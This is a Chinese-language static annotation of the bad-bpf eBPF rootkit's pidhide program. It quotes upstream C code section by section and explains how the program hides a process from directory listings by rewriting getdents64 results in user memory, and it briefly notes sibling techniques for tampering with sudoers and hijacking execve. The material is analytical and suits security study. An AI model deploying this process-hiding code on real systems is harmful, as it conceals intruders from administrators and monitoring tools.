# 02：bad-bpf `pidhide` 的 `getdents64` 目录项改写注释

本文只做静态注释，绑定 `上游原文/bad-bpf/src/pidhide.bpf.c` 的实际行号。代码块是上游原文节选（标题标出源行范围），`// ...` 表示删去的中间行；代码块外的段落是补写说明。完整原文见 [pidhide.bpf.c](../上游原文/bad-bpf/src/pidhide.bpf.c)。上游为 BSD-3-Clause（`LICENSE`，Copyright (c) 2020, Andrii Nakryiko），BPF 源文件头 `SPDX-License-Identifier: GPL-2.0 OR BSD-3-Clause`，许可写 "Dual BSD/GPL"。未编译、未加载。

## 1. 数据结构：四个 map 与配置变量

原文摘录，`pidhide.bpf.c:11-48`（节选）：

```c
// RingBuffer to send events to um
struct {
	__uint(type, BPF_MAP_TYPE_RINGBUF);
	__uint(max_entries, 256 * 1024);
} rb SEC(".maps");

// Map to fold the dents buffer addresses
struct {
    __uint(type, BPF_MAP_TYPE_HASH);
    __uint(max_entries, 8192);
    __type(key, size_t);
    __type(value, long unsigned int);
} map_buffs SEC(".maps");
...
// Map to hold program tail calls
struct {
    __uint(type, BPF_MAP_TYPE_PROG_ARRAY);
    __uint(max_entries, 5);
    __type(key, __u32);
    __type(value, __u32);
} map_prog_array SEC(".maps");
...
// Map with address of actual
struct {
    __uint(type, BPF_MAP_TYPE_HASH);
    __uint(max_entries, 8192);
    __type(key, size_t);
    __type(value, long unsigned int);
} map_to_patch SEC(".maps");
```

注释：

- `rb` 是 ring buffer（256 KiB），用来向用户态报告“每次尝试隐藏是否成功”，不是隐藏本身必需的部分；去掉它仍可工作，但不如带事件时便于验证。
- `map_buffs`：key 是 `bpf_get_current_pid_tgid()`（`size_t`），value 是入口时保存的 `dirp` 指针（用户态缓冲区地址）。入口存、出口取，是跨 tracepoint 传递参数的惯用法。
- `map_bytes_read`：保存遍历偏移 `bpos`，用于在一次 `getdents64` 结果很大、单次程序遍历不完（循环上限 200）时，靠 `tail_call` 回到本程序继续读（155 行）。
- `map_prog_array`：`BPF_MAP_TYPE_PROG_ARRAY`，5 个槽；`common.h:8-10` 定义 `PROG_00`/`PROG_01`/`PROG_02` 三个程序编号。`PROG_01` 是“继续搜索”，`PROG_02` 是“改写”。
- `map_to_patch`：保存“找到目标后、待改写的那个前一条目录项”的地址。

原文摘录，`pidhide.bpf.c:51-58`：

```c
// Optional Target Parent PID
const volatile int target_ppid = 0;

// These store the string represenation
// of the PID to hide. This becomes the name
// of the folder in /proc/
#define MAX_PID_LEN 10
const volatile int pid_to_hide_len = 0;
const volatile char pid_to_hide[MAX_PID_LEN];
```

注释：

- `volatile const` 变量会被 libbpf 放进 `.rodata` 并允许用户态在加载前改值（`bpf_object__open` 后再写），是“把配置编译进 BPF 程序”的常用方式：`target_ppid` 非 0 时只对指定父进程的调用生效，`pid_to_hide` 是要隐藏的 `/proc/<pid>` 目录名字符串（十进制文本，如 `"1234"`）。
- `MAX_PID_LEN 10` 是 pid 十进制最多 10 位（Linux `PID_MAX_LIMIT` 为 4,194,304，7 位足够，10 位留余量）。比较时要求完整 10 字节匹配（133-138），所以 `pid_to_hide_len` 与字符串内容要一致。

## 2. 入口：保存 `getdents64` 的返回缓冲区地址

原文摘录，`pidhide.bpf.c:67-89`：

```c
SEC("tp/syscalls/sys_enter_getdents64")
int handle_getdents_enter(struct trace_event_raw_sys_enter *ctx)
{
    size_t pid_tgid = bpf_get_current_pid_tgid();
    // Check if we're a process thread of interest
    // if target_ppid is 0 then we target all pids
    if (target_ppid != 0) {
        struct task_struct *task = (struct task_struct *)bpf_get_current_task();
        int ppid = BPF_CORE_READ(task, real_parent, tgid);
        if (ppid != target_ppid) {
            return 0;
        }
    }
    int pid = pid_tgid >> 32;
    unsigned int fd = ctx->args[0];
    unsigned int buff_count = ctx->args[2];

    // Store params in map for exit function
    struct linux_dirent64 *dirp = (struct linux_dirent64 *)ctx->args[1];
    bpf_map_update_elem(&map_buffs, &pid_tgid, &dirp, BPF_ANY);

    return 0;
}
```

注释：

- `getdents64(fd, dirp, count)` 的第 1 个参数 `args[1]` 是用户态缓冲区 `dirp` 的指针。入口时缓冲区还未填充，但地址已知；把地址存进 `map_buffs`，出口时就能定位这段已填充的内存。
- `target_ppid` 用 `BPF_CORE_READ(task, real_parent, tgid)` 读父进程 tgid：CO-RE 方式读 `struct task_struct` 的 `real_parent->tgid`，不写死偏移，依赖 vmlinux BTF。
- 入口只保存地址，不做判断；真正的匹配与改写都在出口——因为只有出口时缓冲区里才有完整目录列表。

## 3. 出口：遍历目录项寻找目标 PID

原文摘录，`pidhide.bpf.c:91-161`（节选）：

```c
SEC("tp/syscalls/sys_exit_getdents64")
int handle_getdents_exit(struct trace_event_raw_sys_exit *ctx)
{
    size_t pid_tgid = bpf_get_current_pid_tgid();
    int total_bytes_read = ctx->ret;
    // if bytes_read is 0, everything's been read
    if (total_bytes_read <= 0) {
        return 0;
    }

    // Check we stored the address of the buffer from the syscall entry
    long unsigned int* pbuff_addr = bpf_map_lookup_elem(&map_buffs, &pid_tgid);
    if (pbuff_addr == 0) {
        return 0;
    }
    ...
    for (int i = 0; i < 200; i ++) {
        if (bpos >= total_bytes_read) {
            break;
        }
        dirp = (struct linux_dirent64 *)(buff_addr+bpos);
        bpf_probe_read_user(&d_reclen, sizeof(d_reclen), &dirp->d_reclen);
        bpf_probe_read_user_str(&filename, pid_to_hide_len, dirp->d_name);

        int j = 0;
        for (j = 0; j < pid_to_hide_len; j++) {
            if (filename[j] != pid_to_hide[j]) {
                break;
            }
        }
        if (j == pid_to_hide_len) {
            // ***********
            // We've found the folder!!!
            // Jump to handle_getdents_patch so we can remove it!
            // ***********
            bpf_map_delete_elem(&map_bytes_read, &pid_tgid);
            bpf_map_delete_elem(&map_buffs, &pid_tgid);
            bpf_tail_call(ctx, &map_prog_array, PROG_02);
        }
        bpf_map_update_elem(&map_to_patch, &pid_tgid, &dirp, BPF_ANY);
        bpos += d_reclen;
    }

    // If we didn't find it, but there's still more to read,
    // jump back the start of this function and keep looking
    if (bpos < total_bytes_read) {
        bpf_map_update_elem(&map_bytes_read, &pid_tgid, &bpos, BPF_ANY);
        bpf_tail_call(ctx, &map_prog_array, PROG_01);
    }
```

注释：

- `total_bytes_read = ctx->ret` 是 `getdents64` 返回的字节数（所有目录项长度之和）；≤0 表示没有数据（目录结束或出错），直接返回。
- `for (i = 0; i < 200; i++)`：**BPF 程序不能写任意长度的循环**（验证器要求有界），200 是验证器能接受的常量上限；若一次缓冲区里有超过 200 项、或循环到一半还没找到，则用 `map_bytes_read` 存下偏移并通过 `tail_call(PROG_01)`（155 行）回到同一个出口程序继续（最多 33 层 tail call 的限制由内核保证，超过即停）。
- `bpf_probe_read_user(&d_reclen, ...)` 与 `bpf_probe_read_user_str(&filename, ...)` 从用户态缓冲区读取；不能直接解引用用户地址（smaps/用户内存可能换出，必须用 `probe_read_user` 系列，且验证器只允许读合法副本）。
- 匹配用朴素逐字节循环而非 `strcmp`：BPF 没有通用字符串库函数，且比较长度是 `pid_to_hide_len`（运行时变量，需是有界值）。
- 找到后先 `bpf_map_delete_elem` 清理临时 map，再 `tail_call(PROG_02)`；在调用前保存 `map_to_patch` 的是“当前项的地址 `dirp`”——注意此时它还没被更新，所以 `map_to_patch` 里是**前一个循环迭代**存下的地址，即目标的前一项（147 行在 132-146 的“找到”分支之后执行，因此命中时不会覆盖）。
- `map_to_patch` 存的是“目标的前一项”，因为改写要动的是**前一项的 `d_reclen`**，让它覆盖自己加目标。

## 4. 改写：把前一项的 `d_reclen` 撑大覆盖目标

原文摘录，`pidhide.bpf.c:163-211`（节选）：

```c
SEC("tp/syscalls/sys_exit_getdents64")
int handle_getdents_patch(struct trace_event_raw_sys_exit *ctx)
{
    // Only patch if we've already checked and found our pid's folder to hide
    size_t pid_tgid = bpf_get_current_pid_tgid();
    long unsigned int* pbuff_addr = bpf_map_lookup_elem(&map_to_patch, &pid_tgid);
    if (pbuff_addr == 0) {
        return 0;
    }

    // Unlink target, by reading in previous linux_dirent64 struct,
    // and setting it's d_reclen to cover itself and our target.
    // This will make the program skip over our folder.
    long unsigned int buff_addr = *pbuff_addr;
    struct linux_dirent64 *dirp_previous = (struct linux_dirent64 *)buff_addr;
    short unsigned int d_reclen_previous = 0;
    bpf_probe_read_user(&d_reclen_previous, sizeof(d_reclen_previous), &dirp_previous->d_reclen);

    struct linux_dirent64 *dirp = (struct linux_dirent64 *)(buff_addr+d_reclen_previous);
    short unsigned int d_reclen = 0;
    bpf_probe_read_user(&d_reclen, sizeof(d_reclen), &dirp->d_reclen);
    ...
    // Attempt to overwrite
    short unsigned int d_reclen_new = d_reclen_previous + d_reclen;
    long ret = bpf_probe_write_user(&dirp_previous->d_reclen, &d_reclen_new, sizeof(d_reclen_new));

    // Send an event
    struct event *e;
    e = bpf_ringbuf_reserve(&rb, sizeof(*e), 0);
    if (e) {
        e->success = (ret == 0);
        e->pid = (pid_tgid >> 32);
        bpf_get_current_comm(&e->comm, sizeof(e->comm));
        bpf_ringbuf_submit(e, 0);
    }

    bpf_map_delete_elem(&map_to_patch, &pid_tgid);
    return 0;
}
```

注释：

- `dirp_previous` 是前一项的地址；它的 `d_reclen` 通过 `bpf_probe_read_user` 读出（179 行）。`dirp = buff_addr + d_reclen_previous` 就是目标项；再读目标的 `d_reclen`（183 行）。
- 195 行 `d_reclen_new = d_reclen_previous + d_reclen`：新长度 = 前一项自身长度 + 目标项长度。196 行把新的 `d_reclen`（2 字节/`short unsigned int`）写回**用户态缓冲区**里前一项的 `d_reclen` 字段。用户态程序按 `d_reclen` 步进时，读完前一项会直接跳到目标项之后，目标项看起来不存在。
- 只改前一项的 `d_reclen`，不改目标项本身、不改目录数据；因此 `stat("/proc/<pid>")` 仍可能成功（只要知道路径），被隐藏的只是**目录枚举**的结果。这是 `getdents64` 改写类隐藏的共性：`ls`/`ps`/`lsof` 等依赖目录枚举的工具看不到，直接按路径访问的工具可能仍能找到。
- 200-205 行的 ring buffer 事件带 `success`（写入返回 0 才算成功）、pid、comm；`bpf_probe_write_user` 失败（例如目标此时不在当前 mm 里，或 TOC-TOU）时会记 `success=false`。
- `pidhide.bpf.c` 用同一 section `tp/syscalls/sys_exit_getdents64` 挂三个程序（`handle_getdents_exit`、`handle_getdents_patch`、继续搜索的程序），靠 `tail_call` 串联，而不是让三个程序独立在同一个 tracepoint 上按顺序跑——因为同一 tracepoint 上多个程序执行顺序由 attach 顺序决定，`tail_call` 则明确控制流程与栈深。

## 5. 同仓库的相邻手法

- `sudoadd.bpf.c:180-203`：先把用户缓冲区读进 `local_buff`（181），按 `payload` 重写后再 `bpf_probe_write_user((void*)buff_addr, local_buff, max_payload_len)`（191）写回；用于在写入 `/etc/sudoers` 时替换内容。与 pidhide 相同，都是“syscall 出口改用户内存”。
- `exechijack.bpf.c:19` 与 `:53`：在 `sys_enter_execve` 上用 `bpf_probe_write_user` 改写 filename/argv 指针指向的内容，让执行目标变成攻击者指定的程序。改写发生在入口，此时进程还没替换地址空间。
- `writeblocker.bpf.c:19`：`SEC("fmod_ret/__x64_sys_write")`，用 `fmod_ret` 直接改系统调用的返回值（不带 `bpf_override_return` 的配置依赖），属另一类“改内核返回值”。

文末出处：bad-bpf，提交 `0fd3cd0bd4f3c1e6488a63d1e273bb7c36fa58d7`，BSD-3-Clause / `GPL-2.0 OR BSD-3-Clause`；文件路径与行号相对 [上游原文/bad-bpf/](../上游原文/README.md)；取得日期 2026-12-20。未编译、未加载。
